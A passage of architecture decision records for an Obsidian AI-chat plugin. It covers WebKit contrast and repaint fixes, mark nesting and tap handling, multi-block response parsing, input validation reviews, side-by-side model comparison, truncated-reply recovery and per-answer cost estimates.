**`applyAccentContrast` calls `readableOnAccent(accent, [])`** — the empty-token path the function already documented and supported. `--p-on-accent` is now always `#ffffff` or `#000000`, chosen by WCAG contrast against the resolved accent. `readableOnAccent` keeps its token handling: it is a general function with its own tests, and this is a decision about which caller asks for what.

**Every rule that sets `color: var(--p-on-accent, …)` restates it as `-webkit-text-fill-color`.** Four rules — Send, active toolbar button (and its hover), active effort segment. This is the only way to win on WebKit given `all: unset`, and it is a no-op everywhere else.

**Honesty about what is verified.** The contrast change is unit-tested and provably correct: the tests assert pure values across five accents including the reported indigo, and that the chosen one clears AA in each. The `-webkit-text-fill-color` change is **reasoned, not reproduced** — there is no iOS WebKit here to measure, and the CSS cascade rule it relies on is documented behaviour rather than something I observed failing. If the label is still dark after this, the value is not the cause and the fill property is not the cause, and the next step is to read the computed style on the device rather than add a third guess.

**Alternatives rejected.** *Dropping `all: unset` from `.p-send`* — it is what keeps Obsidian's `button` chrome off our controls, and removing it trades one theme bug for several. *Hardcoding white* — wrong on a pale or yellow accent, which is the case the whole helper exists for. *Raising the AA threshold instead of dropping tokens* — a higher bar still lets a mid-grey through on some accent, and black/white always beat it anyway.

**Consequence:** the primary action is legible on any accent a user can pick, and stops depending on a theme's opinion. +7 tests (853 across 54 files). Build, lint, file-size and tests green. **Not runtime-verified on iOS**, which is where it was reported.

---

### ADR-155 — A segmented control's fill is state, not decoration

**Status:** Active — fixes the effort segment's selection on touch; refines ADR-108's segment styling

**Context:** Selecting an effort level leaves the segment grey; it only turns accent after the sheet is scrolled. Reported against a build where ADR-108 had already "fixed" this control once.

Two mechanisms in the same eleven lines, and the scroll is what identifies which kind of bug this is: **a cascade error cannot be fixed by scrolling.** Scrolling does not change specificity or class state — it forces a composite. So whatever else is wrong, the class is already correct at the moment of the tap and the pixel is not.

**1. The fill was transitioned.** `.p-effort-seg-btn` carried `transition: background-color 0.1s, color 0.1s`. On iOS WebKit a `background-color` transition kicked off by a class toggle inside a touch handler may not paint until the next composite — which a scroll provides, exactly as reported. The control also sits inside `.p-effort-seg`, which is `overflow: hidden` with a `border-radius`: a rounded clip is a known aggravator for exactly this class of deferred background invalidation.

**2. `:hover` was unconditional.** iOS keeps `:hover` applied to the last-tapped element until something else is touched. The hover fill is `--background-modifier-hover` — a grey that, sitting next to the real accent selection, reads as "selected". That is a second grey on the same control, arriving from a different direction, on precisely the element the user just pressed.

**Decision:**

**Remove the transition.** A segmented control's fill answers "which one did I just pick". It has to be true at the moment of the tap, not 100ms later and not at the next composite. `color` goes with it, so the label and the fill can never disagree mid-flight — which is how this presented after ADR-154 set `-webkit-text-fill-color` (not a transitioned property): the label flipped to white instantly while the background lagged, so the selected segment read white-on-grey. ADR-154 did not cause the repaint bug; it changed what the bug looks like, from "nothing happened" to "unreadable". 0.1s was imperceptible either way, so nothing is lost.

**Gate `:hover` behind `@media (hover: hover)`.** The codebase already draws this line twice — the model popover's detail row (`hover: hover`) and the code-block/diagram copy buttons (`hover: none`). The segmented control should have been on the same side of it from the start.

**Why not a JS repaint nudge.** Reading `offsetHeight` after the class toggle would force a synchronous layout and probably work. It is also a guess stacked on a guess, invisible to the next reader, and it treats the symptom of a transition this control should not have had. If the two CSS changes do not fix it, the next step is to read the computed style on the device — not to add a third mechanism.

**Verification, stated plainly.** The JS is correct and was verified by reading: `paintEffort` calls `toggleClass("active", on)` and sets `aria-pressed` synchronously on click, for every button, so the state is right before any paint. The two changes are CSS and **not runtime-verified** — no unit test can observe an iOS composite, and there is no iOS here. What is verified is that the cascade now has only one source of grey on this control, and that nothing about the fill is deferred.

**Consequence:** the selected segment is accent the instant it is tapped. No test delta (853 across 54 files). Build, lint, file-size and tests green.

---

### ADR-156 — The glossary anchor goes where the fork anchor goes

**Status:** Active — corrects ADR-136's anchor placement

**Context:** Reported plainly: the glossary card is the same pattern as the fork card, but it appears at the end of the paragraph containing the term rather than immediately after the term. The code agrees — `ForkController` and `MergeController` both call `lastMark.after(anchor)`; `GlossaryController` called `block.after(anchor)`, resolving `block` with `markEl.closest("p, li, td, th, div")`.

That was deliberate, and the reasoning was written down: a term sits mid-sentence, and splicing a block element into a sentence reflows the text around it, whereas fork and merge marks are deliberate, often sentence-length selections that sit closer to a paragraph boundary.

**Why the reasoning does not survive contact.** The reflow is real, and it is the price — the paragraph breaks at the word. But fork and merge pay exactly the same price, for the same reason, and accepted it. What the paragraph version bought was not "no reflow"; it was "reflow somewhere else", and somewhere else turns out to be worse: **in a long paragraph the definition arrives far below the word that opened it, so the reader has to reconstruct the connection the anchor exists to make.** Proximity is the entire point of an inline anchor. A card at the end of a paragraph is a footnote, and this surface already has footnotes.

A term also **repeats**, which the original reasoning treated as irrelevant and which actually makes distance worse rather than better: several marked words in one paragraph would all open their card in the same place, with nothing to say which word it belonged to.

**Decision:** `markEl.after(anchor)`. ADR-138 already established that the three cards are one component differing only in the stroke of the left rule — solid fork, dashed merge, dotted term, double person. **Where a card appears is part of being that component**, not a per-feature choice, and the divergence was invisible in the CSS that ADR-138 was checking.

**Verification:** the placement tests were checked in the failing direction first — four of the five fail with `block.after(anchor)` restored and pass with `markEl.after(anchor)` — so they assert the change rather than the DOM's default shape. They also pin the two properties that make the placement meaningful: the card is the mark's `nextElementSibling`, and it stays *inside* the paragraph.

**Cost, stated:** the paragraph is now split at the term while the card is open. That is the same thing fork does, it reverses on close, and it is what puts the definition beside the word.

**Consequence:** +5 tests (858 across 55 files), in a new `tests/glossaryAnchor.test.ts` — the anchor had no coverage at all before this, which is why a placement divergence could sit behind an ADR that claimed the cards were identical. Build, lint, file-size and tests green. Not runtime-verified in Obsidian.

---

### ADR-157 — Marks nest; the innermost one owns the tap

**Status:** Active — reverses ADR-136's mark exclusion and replaces ADR-136/138's fixed tap order. Fixes a person-mark bug from ADR-151

**Context:** Asked for directly: a glossary term should still be markable inside a highlighted selection, and a selection should still be highlightable over a marked term.

Only one direction was actually blocked. `findRange`/`paintRange` walk text nodes and split per node, so a favorite painted across a term already works — element boundaries are irrelevant to them. But `repaintTerms` skipped any text node inside `.p-highlight`, `.p-fork-origin` or `.p-merge-link`, so **favoriting a passage silently un-marked every term in it** — the passage a reader is most likely to be working through.

The exclusion's stated reason was avoiding "overlapping wrappers that later unwrapping would have to untangle". They do not overlap, they **nest**: terms paint last (favorites → forks → merges → terms), so a term mark lands strictly inside the deliberate mark, and each unwrapper targets its own class and leaves the other alone. There was no tangle to avoid.

**Decision:**

**Terms may nest inside the three deliberate marks.** Only another term or person mark is still excluded — a term must not nest inside a term.

**`normalize()` before collecting text nodes.** Unwrapping a mark leaves its text split into adjacent nodes, and a term is matched *within a single node*, so a term straddling the seam would silently stop matching. This was latent before and becomes reachable once marks and terms share text.

**The innermost mark owns the tap**, replacing the fixed order (fork → merge → term → favorite). Every candidate is an ancestor of the tap target, so they form a chain and "innermost" is total. It is the right rule because **the outer mark stays tappable everywhere else along its span, while the inner one has nowhere else to be tapped** — a fixed type order leaves a visible mark that does nothing, which is worse than either outcome.

Worth recording: the old order between a term and a deliberate mark **had never fired**, because the painter refused to create the situation it arbitrated. It was written defensively, and the first time the case became real it was wrong. Depth also survives either nesting order, which matters because which mark ends up outside depends on which repaint ran last — a favorite created over an existing term wraps from the inside and inverts the usual order.

**A person mark was dead on tap.** The lookup asked for `.p-term` only, so `.p-person` — painted since ADR-151 — did nothing when tapped. Now `.p-term, .p-person`. That is a straightforward bug from ADR-151, found only because this change made me read the chain.

**Extraction.** The resolution moved to `ui/markTap.ts`, pure and unit-tested, which also paid the ADR-097 budget `SelectionController` broke again. That is the second extraction from this file in as many sessions (`entitySelection.ts` was the first); the file is at its ceiling and every further addition will have to buy its way in.

**Alternatives rejected.** *Keeping the type order and accepting dead marks* — a mark that cannot be opened is worse than either choice about which opens. *Resolving by mark type at paint time instead* (e.g. refusing to paint a term inside a fork) — that is the exclusion this ADR removes, with the same cost. *Normalizing the nesting order after every paint* — choreography across three controllers to make depth predictable, when depth is already sufficient.

**Verification:** both halves were checked in the failing direction. Restoring the exclusion fails four of the new painter tests; the tap tests cover nesting in both directions, including the inverted order a favorite painted over a term produces. Two tests in `tests/termPainter.test.ts` asserted the old exclusion and were rewritten — they are now the clearest statement of what changed.

**Consequence:** +19 tests (875 across 56 files). Build, lint, file-size and tests green. Not runtime-verified in Obsidian.

---

### ADR-158 — A response is a list of blocks, and "" is not a diagnosis

**Status:** Active — fixes the favorites summary producing no card; hardens `callUtility` on two providers

**Context:** Reported as: the favorites summary runs, and the box never appears. No error.

The UI path was innocent — mounting the real view and calling `summarizeFavorites` with a stubbed router renders the card correctly, and `buildFavoritesDigest` is fine including the orphaned-favorite case. The defect is one line in `AnthropicService.callUtility`:

```ts
const block = response.content[0];
return block?.type === "text" ? block.text.trim() : "";
```

**A response is a *list* of content blocks, and text is not guaranteed to lead it.** With extended thinking the first block is a `thinking` block; a server-side tool use can precede the answer too. In those cases this returns `""`.

**Why the favorites summary and not everything else.** Most utility calls run on `this.fastModel`. `generateSummary`, `generateSummaryWithTitle` and `generateFavoritesSummary` are the only ones that run on `resolveModel(conversation.model)` — the conversation's own model. On a reasoning-capable model at high effort, a leading non-text block is the normal case rather than the exception. The reporter's own conversation settings screenshot two messages earlier showed Opus 5 with effort *Hoch*.

**Why it was invisible.** `callUtility`'s documented contract is "return "" on empty/error", and the callers read `""` as "nothing to show": `runFavoritesSummary` returned early without a Notice, and `summarizeFavorites` skipped the render. A successful call that produced no text and an error that was swallowed were the same value, and neither said anything. **A sentinel that means both "nothing" and "it broke" cannot be reported on.**

**Decision:**

**Collect every text block.** Filter the content list to `type === "text"` and join. Never index 0, never infer from one block's type whether the response had text.

**Same fix on Mistral.** Its `content` is a string *or* a list of content chunks, and the list case returned `""` — the identical shape of bug, waiting for a model that returns chunks. OpenAI's shape has one `choices[0].message.content` string and is fine.

**Say something when the result is empty.** `runFavoritesSummary` now shows a Notice naming the likely cause (raise the token limit on a reasoning model) instead of returning silently. This does not fix the bug; it makes the next one of its kind reportable in one step instead of four rounds of probing.

**Write to the conversation the store holds.** `renderSummaryCards` re-reads through `getConversation()`, so the summary is written to `conversationStore.getById(conv.id) ?? conv`. Defensive rather than diagnosed — the captured reference and the stored one are the same object today — but a card can only appear if the object the renderer reads is the one that got the summary, and that invariant should not be implicit.

**Verification:** checked in the failing direction — restoring `content[0]` fails three of the five new tests (leading thinking block, several text blocks, leading tool use), and the two that still pass are the ones that were never broken. The UI path was ruled out by reproduction, not by reading.

**What this says about the earlier work.** The bug is old, not recent. What changed was the reporter's model and effort setting, which moved a leading `thinking` block from rare to routine. **"Recently introduced" describes when a latent bug became reachable at least as often as it describes a new one**, and the four things I checked first were all recent changes of mine, none of which were involved.

**Consequence:** +5 tests (880 across 56 files). Build, lint, file-size and tests green. Not runtime-verified against a live Anthropic response.


---

### ADR-159 — Validate at the boundary, and let the tooling say no

**Status:** Active — the outcome of the 2026-09-16 whole-codebase quality and security review (engineering-review #124–#178)

**Context:** The review was asked for at least fifty fixes, with maintainability, usability, performance and observability weighted highest. It found them without difficulty, and that is the finding worth recording: the defects were not scattered oddities but a small number of *shapes*, each repeated wherever the same kind of value crossed the same kind of boundary.

**Shape 1 — trusted input.** `mergeSettings` was `Object.assign({}, DEFAULT_SETTINGS, saved)`, so a `null`, a string where a number was expected, or an unknown provider from a sync conflict landed in `settings` and failed far away — as `vaultContextFolders.map is not a function` or an exhaustive-switch throw. `parseConversations` proved `id` and `messages` and nothing else; a record with `contextNotes: null` threw on first render. A template's `auto_prompt` was cast to string and sent verbatim. A model's tool-call arguments that failed to parse were executed as `{}`. The data.json watcher hardcoded `.obsidian` and never fired on a vault with a custom config directory — and never said so, because a missing file is its idle case.

**Shape 2 — silent failure.** `create_note` on an existing path overwrote it, through `writeNote`'s create-or-modify convenience, with no confirmation naming the note. `todayISO()` was UTC, so a conversation started at 23:30 in Berlin was filed under yesterday. The header's copy-link built its own deep link and had dropped the `vault` parameter. A `TypeError` from a programming error was classified as a network failure, retried twice and shown as connectivity. `generateConversationTitle` returned `"New Conversation"` on an empty reply and the auto-title path renamed the dated conversation to that. A `sendMessage` failure before the provider ran left `isStreaming` true — input disabled, Send reading "Stop" — with an unhandled rejection as the only trace.

**Shape 3 — rules in prose.** CLAUDE.md forbids `toLocaleDateString` (ADR-139) and HTML-string injection; nothing checked either. `tsconfig` had only `strictNullChecks`; `strict` passed with zero errors and `noUnusedLocals` found one dead field. The file-name sanitizer regex existed in three files, the deep-link builder in three, the default-model ternary in two.

**Decision:**

**Validate where the value enters, not where it is used.** `mergeSettings` type-checks every saved value against its default and rejects unknown enum values; `sanitizeConversationFields` repairs the scalars the app reads unguarded; `sanitizeMessages` drops a message without a usable role or id; `TemplateLoader` validates `auto_prompt` and integer `max_tokens`; `parseToolArguments` returns an `Error:` tool result the model can act on. Read-path guards further in stay as defense in depth, but they are no longer the only line.

**A write that can destroy content is a distinct operation.** `NoteWriter.createNote` refuses an existing path; the `create_note` tool uses it. `writeNote`'s overwrite is for `rewrite_note`, which the user confirms by name. Paths are normalized once (`normalizeVaultPath`), `ensureFolder` tolerates the folder appearing under it, and every summary-note frontmatter scalar is YAML-quoted.

**One retry policy, and it is visible.** The Anthropic and OpenAI clients are built with `maxRetries: 0`; `runStreamRound`'s two retries are the policy and they appear in the debug log. `streamMessage` logs one line per turn — duration, rounds, chars, tokens — and one on error, so a slowness or cost report can be answered from the console.

**`""` and `undefined` are not diagnoses** (extending ADR-158). An empty generated title keeps the dated name; an empty summary on resume is refused with a notice; a clipboard denial says "copy failed"; the chapter-name backfill stops on the first failure instead of logging one warning per message, and does not start at all without a key.

**Tooling encodes the rules.** `strict`, `noImplicitReturns`, `noFallthroughCasesInSwitch`, `noUnusedLocals`, `noUnusedParameters` in `tsconfig.json`; `eqeqeq` (null-tolerant), `no-restricted-properties` for `toLocaleDateString`/`toLocaleTimeString`, and `no-restricted-syntax` for `innerHTML`/`outerHTML`/`insertAdjacentHTML` in ESLint. A rule the linter can state is a rule a future session cannot forget.

**One builder per fact.** `safeNoteName`, `normalizeVaultPath`, `yamlString` (pathUtils), `resumeDeepLink` (utils), `EMBEDDING_MODEL_IDS` / `RELATED_SIMILARITY_PRESETS` (embeddingModels) replace their copies.

**Three principles for what follows** (also in CLAUDE.md):

1. **Every boundary validates.** A value from disk, a note, a template, a model or the clipboard is untrusted until a function with a test has said otherwise — and the fallback is the default, never the raw value.
2. **Silence is a bug.** An empty result, a swallowed catch, a no-op on a missing file: each must either say something to the user, log something a report can quote, or be proven to be the idle case. `catch {}` needs a comment naming why silence is right.
3. **If it is a rule, the tooling enforces it.** A convention worth writing into CLAUDE.md is worth a lint rule, a compiler flag, or a test that fails in the forbidden direction. Prose is for the reasoning; the guard is for the regression.

**Verification:** each fix has a test that fails in the old direction where one can be written headlessly (+46: 926 across 58 files); the SDK retry change, the watcher path and the clipboard path are runtime-only and are documented as such. Build, lint, file-size (sidebar.ts 1891 → 1885 via `ui/emptyState.ts`) and tests green.

**Consequence:** the review's target was fifty; fifty-five landed. Not done, and deliberately: a request timeout on utility calls (the SDK's ten minutes stands), a `Bearer` header for Tavily (the body field works and is tested), and the delete-exchange gesture's hand-rolled long-press (it needs `preventDefault` on `touchstart`, which the shared helper's passive listener cannot give).


---

### ADR-160 — Compare models on the last exchange; the conversation ends with the user turn while it is pending

**Status:** Active — new capability

**Context:** The ask: from the long-press on the last user bubble, a third option next to delete and cancel — re-run the same prompt on another model, keep the answers side by side and comparable, then choose one as the conversation's answer while the others are stored as forks. Three product questions were put to the user and answered: the option runs **only the last user turn** (not the input draft); the candidates run **sequentially into one card with a tab per model** (not parallel columns); non-kept answers become **forks at the prompt, and sending is blocked until one is kept**.

**The invariant.** Everything else follows from one rule: *while a comparison is pending, the conversation ends with the user turn.* `startComparison` removes the existing answer from `messages` and stores it as candidate 0. Consequences:

- **The provider path is untouched.** `prepareStream` slices the trailing user message off history and sends it as the new turn — exactly the state a pending comparison leaves the conversation in. A candidate run is `llmRouter.streamMessage({ ...conv, provider, model, writeMode: "none" }, prompt.content, prompt.attachedNotes ?? conv.contextNotes, …)` through the same streaming state as a normal send, so Stop works, the input is disabled, and no provider gained a second abort controller.
- **History never holds two answers to one prompt.** There is no "pending" flag on a message and no filtering when history is sent. Sending is blocked (`comparePending`) because a new turn would have to choose an answer silently, which the user declined.
- **Cancel is trivial.** Put candidate 0 back.
- **Load-time repair is decidable.** `normalizeComparison` drops a comparison whose prompt is no longer the last message or that has no candidate with content, restoring candidate 0 where it can — a run the app closed on leaves an empty candidate, which is dropped.

**Keep.** `keepCandidate` appends the chosen candidate as the assistant message (its candidate id becomes the message id, so candidate 0 kept is byte-identical to the original turn — favorites and merge links on it still resolve) and returns a `ForkSpec` per other candidate: the source's settings with that candidate's provider/model, `[prompt, answer]` as its two messages, `forkedFromMessageId` = the kept message, name `<conversation> · <Model>`. Favorites and merge links on a non-kept answer travel with it into its fork rather than being deleted. `ConversationService.createComparisonFork` does the vault I/O. No `forkedFromSelection`: the whole exchange is the branch point, so the fork banner shows the source and its summary and the navigator lists the fork, but no origin mark is painted in the source — there is no passage to mark.

**Tools during a run.** `writeMode: "none"` withholds the note-writing tools from a candidate and the tool callback declines them with a readable error; web search stays on when research mode is on. A second model writing into the vault while the user is still choosing is a side effect they never asked for.

**Where it lives.** `services/comparison.ts` is pure (`startComparison`, `addCandidate`, `removeCandidate`, `keepCandidate`, `cancelComparison`, `forkNameFor`, `normalizeComparison`); `ui/ComparisonController.ts` owns the card, the picker (`suggest/ModelSuggest.ts`, a `FuzzySuggestModal` over keyed catalog models minus those already answering — not the header popover, which changes the conversation's model) and the run; `ui/ExchangeActionsController.ts` is the long-press bar, extracted from the view when it gained its third button. The card reuses the fork anchor's grammar (accent left rule, mono caps label) with tabs instead of a title; the active tab's fill is state and has no transition (ADR-155).

**Verification:** 22 pure tests (`tests/comparison.test.ts`) and 4 mounted-view tests (start removes the row and paints one tab; send is blocked; keep appends the message and creates the fork conversation with the expected name, model, branch point and messages; discard restores the original). The picker and a live candidate stream are runtime-only. Build, lint, file-size and tests green.

**Consequence:** +26 tests (949 across 59 files). `Conversation.comparison?` is additive and backfill-safe. sidebar.ts 1853 → 1763, ceiling lowered.


---

### ADR-161 — One implementation per interaction; pay for the keystroke; inherited stays inherited

**Status:** Active — the outcome of the second whole-codebase review (engineering-review #181–#236)

**Context:** The first review (ADR-159) read the services and persistence layers closely and the UI layer only for its wiring. This pass inverted that: every controller under `ui/`, both settings surfaces, the embedding and retrieval layer, the stylesheet, and the comparison code written the day before, read with fresh eyes. It found 56 defects. Three of the first review's principles held up — "silence is a bug" fired four more times, every time in code older than ADR-159 — and three new shapes emerged that the first three did not name.

**Shape 1 — the second copy.** The model popover, the navigator, the fork menu, the Send menu and the history panel each hand-rolled the same dismissal: add a capturing `document` listener *one tick later* (so the opening press does not close the surface), remove it on close. Four of the five had the same latent leak: a close before that tick — a conversation switch, a view rebuild — ran the cleanup before the listener existed, and the listener was added afterwards to nobody. The history panel had fixed its own copy months earlier; the fix never travelled. The same shape: a fifth hand-rolled 500 ms long-press in the history rows; two copy-to-clipboard buttons that turned a denied clipboard into an unhandled rejection; two identical parameter-support `switch`es (settings tab, conversation modal) that a new model would have desynchronized silently; `registerDomEvent` through the *view* on elements the fork anchor recreates on every open, leaving one dead listener set per open until unload.

**Shape 2 — work proportional to the corpus, not the keystroke.** `rankConversations` re-tokenized every conversation's full text on every keystroke of the conversation search; the `#` picker re-tokenized every vault file's title and headings on every character; the history rows ran a filter over all conversations per row to count forks (O(n²)); `looksTimeSensitive` compiled ~100 `RegExp`s per send; and every character typed into a settings text field called `saveSettings()`, which rewrites the *entire* `data.json` — settings and every conversation — and runs eviction. None of these showed at ten conversations. All of them show at two hundred.

**Shape 3 — a shown default becoming a stored one.** The conversation modal prefilled temperature and max-tokens with the *resolved* default and labelled them `· Standard` — then wrote both back on Save whether or not the user touched them. A conversation that had been following the global setting stopped following it the first time its settings were opened, with no visible change. CLAUDE.md already stated the rule for `theme` and `outputLanguage` ("undefined means follow; never copy the default in"); two fields in the same modal broke it.

**Decision — three principles, alongside ADR-159's three:**

4. **One implementation per interaction.** `ui/outsideDismiss.ts` is the one deferred dismisser (pointer, touch, Escape; disposer safe before the tick). `attachLongPress` gained the press point and a `touchOnly` mode so the history rows could use it. `copyWithFeedback` is the one clipboard button. `parameterSupport(provider, model)` is the one support rule. ESLint's `no-restricted-syntax` now rejects `document.addEventListener` / `window.addEventListener` outside an allow-list of files that own both the add and the remove — a new surface uses the helper or names its reason in the config.
5. **Pay for the keystroke, not the corpus.** `rankConversations` accepts pre-tokenized haystacks; the history panel and the `#` picker cache token sets for the life of the panel; fork counts are one pass per build; the cue patterns are compiled once; `PluginDataStore.saveSettingsSoon()` coalesces typed settings into one write 400 ms after the last key, flushed when the tab closes.
6. **Inherited stays inherited.** Save writes `undefined` for an override the user did not touch. The readout may say what applies; the record says what was chosen.

**Also in this round, under the first three principles:** four summary flows and the LLM-rename now report an empty result (ADR-158 applied to code that predated it); `deserializeIndex` refuses a truncated file instead of yielding short vectors that made every later `cosine()` throw; a glossary term whose file name had to be sanitized (`C#` → `C-`) keeps its real name in a `term` property; the glossary cache is invalidated on delete and rename, not only on modify; the Person button is hidden over user bubbles like Define; Insert-into-note checks that the remembered editor's leaf still exists; a model switch to a provider without a key says so at once; the delete-conversation flow has one copy; 22 hover *fills* moved under `@media (hover: hover)` and the toolbar toggle's state fill lost its transition (ADR-155, applied to the rest of the stylesheet); the model popover's hardcoded `rgba` shadow became the theme's `--shadow-l`.

**Where the principles live.** The canonical list is the "Engineering principles" section of `CLAUDE.md`, because that file is the one every session reads before it touches code — a principle stored anywhere else is advice, not a rule. Each principle names the guard that enforces it (a lint rule, a compiler flag, a helper, a test), and the reasoning behind it lives in its ADR. `docs/engineering-review.md` keeps the history of what each principle caught. This is deliberately not a fourth document: three places with three jobs (rule, reason, record) is already the maximum that stays in sync.

**Verification:** +18 tests (967 across 60 files): the dismisser's deferred-dispose case (the leak), the press point and `touchOnly`, truncated-index rejection, the `term` property round-trip, token-set scoring parity, `parameterSupport`, the root templates folder. Lint, file-size, build and tests green. Runtime-only: the settings debounce flush on tab close, the iOS sticky-hover change.

### ADR-162 — A cut-off reply says so, and the token rule lives in one place

**Context.** The thesis from the product side: most users do not know what a model switch implies, least of all that a reasoning model spends the same max-tokens budget on hidden thinking before it writes a visible word. Two things made that thesis a bug rather than a training problem. First, both providers *report* why a stream stopped — Anthropic `stop_reason: "max_tokens"`, OpenAI and Mistral `finish_reason: "length"` — and `runStreamRound` mapped every non-tool stop to `"done"`, so a reply cut at the cap rendered exactly like a finished one, and an empty reasoning reply (budget entirely spent on thinking) made the streaming bubble vanish with no word said. Principle 2, in the most literal form. Second, the one signal that did exist, the orange triangle beside Send, kept its explanation in a `title` tooltip, which a phone never shows; and the settings modal, where the switch actually happens, said nothing at all when a conversation pinned to 2000 tokens moved onto a reasoning model — only an *untouched* field followed the model.

**Decision.** Four layers, one rule.

1. **The stop reason survives.** `RoundResult.truncated` is set by all three providers; `BaseProvider.streamMessage` passes `{ truncated }` to `onComplete` as a third argument (`StreamFinish`); the view stores `Message.truncated: true` and `sanitizeMessages` drops any other value. The turn's debug line logs it.
2. **One rule.** `services/settingsAdvice.ts` — `maxTokensAdvice(model, conversationMaxTokens, globalMaxTokens)` — is the only place that decides a limit is too low and what to do about it. It returns `clear` when the conversation's own override is the low value and dropping it lets the model-aware default apply (principle 6: the override then follows the model again), and `pin` only when clearing cannot help because the global setting is the low value. The modal's advice line, `ui/SendHintController.ts` and the recovery card all read it, so they cannot disagree.
3. **Recover in place.** `ui/TruncationController.ts` paints a card under a truncated answer in the fork anchor's grammar, in this UI's warning colour: the cause with the number, and on the *last* answer only, three actions — **Continue** (sends a fixed continuation prompt as a new turn, keeping the user's draft), **Retry with N** (doubles the cap via `raisedMaxTokens`, splices the exchange through the shared `spliceExchange`, re-sends the prompt), **Compare** (the ADR-160 flow). Retry is withheld, not made destructive, when a star or merge link sits on the answer. An empty reply now always says something; an empty *truncated* reply says the budget went on thinking.
4. **Explain before the switch.** Model rows carry a `MODEL_PROFILE` line — speed · depth · cost as 1–3 tiers — and reasoning rows say they need a bigger budget. Tiers, not prices: prices change monthly, the ranking does not, and a test requires a profile for every catalog entry.

**Rejected.** Auto-raising the limit on model switch (a stored value is a user decision; the advice offers, the user confirms). A hidden continuation that stitches the second half onto the first message (the transcript would no longer match what was sent; a visible "Continue" turn is honest and costs one bubble). Parallel per-candidate retries (still no per-request abort controller). Local usage counters (nowhere to show them yet).

**Assumptions to check on a device.** `RETRY_MAX_TOKENS_CEILING = 65536`: a model with a lower output cap rejects the third doubling with an ordinary API error, which is the intended failure mode. The Continue prompt is a fixed sentence in the output language's locale, not the model's; a model answering in another language still understands it.

**Verification.** +30 tests (997 across 63 files): the three providers' stop reasons, `maxTokensAdvice` (switch → clear, low global → pin, plain model → nothing), `raisedMaxTokens`, `spliceExchange` (favorites and merge links go with the answer, save boundary stays consistent), the sanitizer's `truncated` guard, profile completeness, and view tests for the card (paints, three actions, Continue keeps the draft, Retry raises and re-sends, withheld under a star, no actions on an earlier answer, empty truncated reply) and the Send hint (same rule as the modal).

### ADR-163 — The cost of an answer is an estimate from a date-stamped table, shown where the tokens already are

**Context.** Every assistant message already records its model and token usage, and the turn label already shows `↑1.628 ↓941`. Tokens are the provider's unit; money is the user's. The question "what did this answer cost me" was answerable from stored data and was not answered anywhere. Meanwhile the toolbar carried a *next-send* token estimate (`next ~4.2k`, #28) — a prediction about a send that had not happened, derived from the last usage plus the draft's character count, competing for the narrowest row in the panel with the Send button and the max-tokens warning.

**Decision.** `models/modelPricing.ts` holds USD list prices per million tokens for every catalog model (input, output, and for Anthropic cache read and cache write), under `PRICING_AS_OF`. `estimateCost(model, usage)` prices the four counts at their own rates; a model with no row returns `null` and the label adds nothing — a missing number is honest, a wrong one is not, and a completeness test keeps the table in step with the catalog. The label reads `… · ↑1.628 ↓941 · ≈ $0.012`: computed at render time, so every past answer gets a number and nothing new is stored; two significant digits below a dollar, two decimals above, `<$0.0001` under half a hundredth of a cent. The tooltip names the as-of date and that web search is billed separately. The comparison card's tab meta and the history panel's row sub-line carry the same estimate — per candidate, and summed per conversation with a `+` when some answers came from an unpriced model. One setting, `showCost` (default on), hides all three. The next-send estimate is removed: the label now answers the question the estimate was guessing at, after the fact and exactly.

**Addendum (same day) — the table is a setting, and it says what it is.** Two things followed from "entered from memory". First, the prices are editable: `settings.priceOverrides` holds per-model corrections (input and output USD per million), rendered under a *List prices* heading in the settings tab as one row per catalog model with the built-in value as placeholder; an empty field means the built-in value, cache prices follow the input price at the built-in ratio, and an override never creates a row for a model that has none. `sanitizePriceOverrides` guards the table on load (principle 1: a NaN price would otherwise render `$NaN` on every label). Second, the disclaimer is part of the feature, not a footnote: the settings section opens with it, the toggle's description repeats its core, and the label tooltip carries the short form. The wording says four things in order — it is an estimate, not a bill; it comes from the provider's token counts and this table; the table ships as of a date and may be outdated or wrong for the user's account, region or plan; the provider's invoice is the only authoritative record. That is the sentence that matters if a stale price ever misleads someone: the plugin never claimed to know the bill.

**Addendum 2 (same day) — the snapshot, the pipeline, and off by default.** Three decisions after the table became editable. (1) *The cost is stored after all.* The first cut priced every answer at render time so a corrected table would correct the past; that is exactly wrong once prices change, because an answer from May re-priced with September's table is neither the bill nor the estimate the user saw. `Message.cost: { usd, asOf }` is written when the stream completes, with the prices in force then; the label and the conversation total prefer it, and only a message that predates snapshots is priced live. A user's price correction therefore applies from now on — a correction is knowledge, not evidence about the past. `sanitizeMessages` drops a malformed snapshot. The "Rejected" entry below records the earlier reasoning and is superseded on this point. (2) *Prices update through a pull request, never a fetch.* `scripts/update-pricing.mjs` pulls models.dev, maps every catalog model to its upstream id, rewrites the GENERATED block of `models/modelPricing.ts` and fails loudly on an unmapped model or a changed schema; `.github/workflows/update-pricing.yml` runs it weekly and opens a PR when a price changed, and the release checklist names the same script as the manual fallback. The release build reads only committed source: a fetch at build time would be unreviewed and non-reproducible, a fetch at run time a third-party call from every vault. A round-trip test keeps a hand edit and the script agreeing on formatting. models.dev was unreachable from the environment that wrote the script, so the first CI run verifies the schema and the id mapping. (3) *`showCost` defaults to off.* A number that can be wrong is opt-in; the disclaimer is the first thing the toggle's neighbourhood shows.

**Addendum 3 (same day) — no price table in the settings, and no per-user overrides.** Addendum 1 made the table editable: twenty-three rows with two fields each, the longest section of the settings tab, for a correction that helps one vault. Once the prices come from models.dev through a weekly pull request (addendum 2), the right place to fix a wrong price is upstream, where it fixes everyone's; a local override would also let a user's table and the shipped table disagree about the same model on the same day. `settings.priceOverrides`, `resolvePricing`, `sanitizePriceOverrides`, the rows and their strings are removed. What stays in the settings is the toggle and the disclaimer, which now names models.dev as the source with a link, says the prices are refreshed with each release and gives the build's as-of date. The label tooltip names the source too.

**Rejected.** Storing the cost on the message (prices change; a stored number would freeze the wrong one, and the counts are already there). Currency conversion (providers bill in USD; a rate would be a second table that rots faster). Including web-search cost (Tavily bills per call, not per token, and the plugin never sees the invoice). Keeping the next-send estimate alongside (two numbers in two units on one row, one of them a guess).

**Assumptions to check.** The prices were entered from memory on the as-of date and must be verified against the providers' price pages before release; the three Claude 5 rows assume Opus-tier pricing.

